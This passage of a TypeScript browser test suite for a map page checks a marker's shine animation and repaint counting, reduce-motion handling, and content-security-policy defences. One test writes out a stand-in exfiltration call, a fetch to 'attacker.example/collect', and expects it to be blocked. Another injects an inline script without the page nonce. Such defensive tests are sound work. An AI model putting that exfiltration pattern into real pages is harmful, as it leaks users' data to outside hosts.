      try {
        await page.evaluate(`window.__settle('trophy drawn')`);
        expect(await page.evaluate<boolean>(`window.map.hasImage(${JSON.stringify(id)})`)).toBe(
          true
        );
        expect(
          await page.evaluate<number>(
            "window.map.queryRenderedFeatures({ layers: ['pr-icon'] }).length"
          )
        ).toBeGreaterThan(0);
      } finally {
        await page.close();
      }
    },
    PAGE_TIMEOUT_MS
  );

  describe('the shining trophy', () => {
    const SHINE_PASSES_MS = 2400 * 3;

    /** A page with a marker per entry, each flagged recent or not, on the shining-or-still layer. */
    async function openMarkers(recent: boolean[], reduceMotion = false) {
      const page = await browser.open({
        html: flatSurfaceHtml(),
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      await page.evaluate(HELPERS);
      await page.evaluate('window.__waitForMap(30000)');
      await page.evaluate(`window.__settle('first draw')`);
      // A clock the test can push forward, so the light's three passes need no seven seconds of
      // waiting. It still runs: a frozen one holds the renderer's symbol fade at zero and the map
      // never goes idle.
      await page.evaluate(`
        window.__skew = 0;
        var realNow = performance.now.bind(performance);
        performance.now = function() { return realNow() + window.__skew; };
        // Only the frames the shine asks for are counted: the map's own symbol fade and the
        // test's settle request frames of their own.
        window.__repaints = 0;
        window.__inShine = false;
        var trigger = window.map.triggerRepaint.bind(window.map);
        window.map.triggerRepaint = function() { if (window.__inShine) window.__repaints++; trigger(); };
        window._veloqReduceMotion = ${reduceMotion};
      `);
      await page.evaluate(
        buildApplyScript({
          images: [trophyIcon(false), shiningTrophyIcon(false)],
          sources: {
            pr: {
              kind: 'geojson',
              data: {
                type: 'FeatureCollection',
                features: recent.map((isRecent, index) => ({
                  type: 'Feature',
                  properties: { isRecent },
                  geometry: {
                    type: 'Point',
                    coordinates: ROUTE[Math.min(index, ROUTE.length - 1)],
                  },
                })),
              },
            },
          },
          layers: [
            {
              id: 'pr-icon',
              type: 'symbol',
              source: 'pr',
              layout: {
                'icon-image': prMarkerIconImage(false),
                'icon-size': 0.6,
                'icon-allow-overlap': true,
                'icon-ignore-placement': true,
              },
            },
          ],
        })
      );
      return page;
    }

    const COUNT_RENDERS = `
      (function() {
        var image = (window._veloqShining || {})[${JSON.stringify(shiningTrophyIconId(false))}];
        window.__renders = 0;
        if (!image) return false;
        var render = image.render.bind(image);
        image.render = function() {
          window.__inShine = true;
          var redrawn = render();
          window.__inShine = false;
          if (redrawn) window.__renders++;
          return redrawn;
        };
        return true;
      })()
    `;

    const WAIT_FOR_RENDERS = `
      new Promise(function(resolve) {
        var waited = 0;
        var timer = setInterval(function() {
          waited += 50;
          if (window.__renders > 0 || waited > 3000) { clearInterval(timer); resolve(window.__renders); }
        }, 50);
      })
    `;

    it(
      'plays for a recent marker, then stops after three passes and asks for no more frames',
      async () => {
        const page = await openMarkers([true]);
        try {
          expect(await page.evaluate<boolean>(COUNT_RENDERS)).toBe(true);
          expect(await page.evaluate<number>(WAIT_FOR_RENDERS)).toBeGreaterThan(0);
          expect(await page.evaluate<number>('window.__repaints')).toBeGreaterThan(0);

          await page.evaluate(`window.__skew += ${SHINE_PASSES_MS + 1}`);
          // The pass that finds the loops spent draws the still metal and asks for nothing more.
          await page.evaluate(`window.map.triggerRepaint()`);
          await page.evaluate(`window.__settle('shine over')`);
          const repaints = await page.evaluate<number>('window.__repaints');
          const renders = await page.evaluate<number>('window.__renders');
          await page.evaluate(`window.map.triggerRepaint()`);
          await page.evaluate(`window.__settle('still')`);
          expect(await page.evaluate<number>('window.__repaints')).toBe(repaints);
          expect(await page.evaluate<number>('window.__renders')).toBe(renders);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'never asks for a frame under reduce motion',
      async () => {
        const page = await openMarkers([true], true);
        try {
          expect(await page.evaluate<boolean>(COUNT_RENDERS)).toBe(false);
          await page.evaluate(`window.__settle('still trophy')`);
          expect(await page.evaluate<number>('window.__repaints')).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'never renders the image for a marker that is not recent',
      async () => {
        const page = await openMarkers([false]);
        try {
          expect(await page.evaluate<boolean>(COUNT_RENDERS)).toBe(true);
          await page.evaluate(`window.__settle('older marker')`);
          expect(await page.evaluate<number>('window.__renders')).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );
  });

  it(
    'fails a renderer whose setTerrain throws',
    async () => {
      const broken =
        "maplibregl.Map.prototype.setTerrain = function() { throw new Error('setTerrain is broken'); };";

      const surface = PAGES.find((target) => target.name === 'map surface');
      if (!surface) throw new Error('the map surface page is not in the list');
      const { failures } = await smoke(browser, surface, broken);

      expect(failures.some((failure) => failure.includes('setTerrain is broken'))).toBe(true);
    },
    PAGE_TIMEOUT_MS
  );

  it(
    'an inline script without the page nonce does not run, and the map still draws',
    async () => {
      const injected = '<script>window.__injected = true;</script>';
      const html = flatSurfaceHtml().replace('<body>', `<body>${injected}`);
      const page = await browser.open({
        html,
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      try {
        await page.evaluate(HELPERS);
        await page.evaluate('window.__waitForMap(30000)');
        await page.evaluate(`window.__settle('first draw')`);
        const injectedRan = await page.evaluate<boolean>('window.__injected === true');

        expect(injectedRan).toBe(false);
      } finally {
        await page.close();
      }
    },
    PAGE_TIMEOUT_MS
  );

  it(
    'a page script cannot fetch from an address outside the policy',
    async () => {
      const page = await browser.open({
        html: flatSurfaceHtml(),
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
        afterRenderer:
          "fetch('https://attacker.example/collect?d=1')" +
          ".then(function () { window.__exfil = 'sent'; }," +
          " function () { window.__exfil = 'blocked'; });",
      });
      try {
        await page.evaluate(HELPERS);
        await page.evaluate('window.__waitForMap(30000)');
        await page.evaluate(`window.__settle('first draw')`);
        const exfil = await page.evaluate<string | null>(`
          new Promise(function (resolve) {
            setTimeout(function () { resolve(window.__exfil ?? null); }, 500);
          })`);

        expect(exfil).toBe('blocked');
      } finally {
        await page.close();
      }
    },
    PAGE_TIMEOUT_MS
  );
});
